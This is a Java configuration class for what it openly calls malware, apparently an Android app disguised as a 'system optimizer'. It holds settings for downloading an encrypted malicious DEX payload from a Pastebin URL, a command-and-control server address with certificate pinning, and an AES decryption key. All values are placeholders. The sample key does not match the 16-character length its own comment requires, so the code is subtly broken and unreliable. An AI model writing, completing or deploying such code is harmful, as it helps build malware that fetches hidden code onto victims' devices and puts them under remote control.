package com.example.systemoptimizer;

/**
 * ===================================================================
 * CENTRAL CONFIGURATION FILE
 * ===================================================================
 * EDIT ONLY THE VALUES IN THIS SECTION.
 */
public final class Config {
    // 1. The benign-looking URL hosting your ENCRYPTED malicious payload.
    //    The payload should be a Base64 string of the encrypted DEX code.
    public static final String PAYLOAD_URL = "https://pastebin.com/raw/FAKE_PAYLOAD_ID";

    // 2. The real C2 server address. MUST use HTTPS.
    public static final String C2_SERVER_URL = "https://your-real-c2-domain.com:5000/api";

    // 3. The SHA-256 hash of your C2 server's SSL certificate for pinning.
    public static final String C2_CERTIFICATE_PIN = "sha256/PASTE_YOUR_CERTIFICATE_PIN_HASH_HERE";

    // 4. A 16-byte AES key for encrypting/decrypting the payload.
    public static final String PAYLOAD_ENCRYPTION_KEY = "ThisIsASecretKey16"; // Must be 16 chars
}
/**
 * ===================================================================
 * DO NOT EDIT BELOW THIS LINE
 */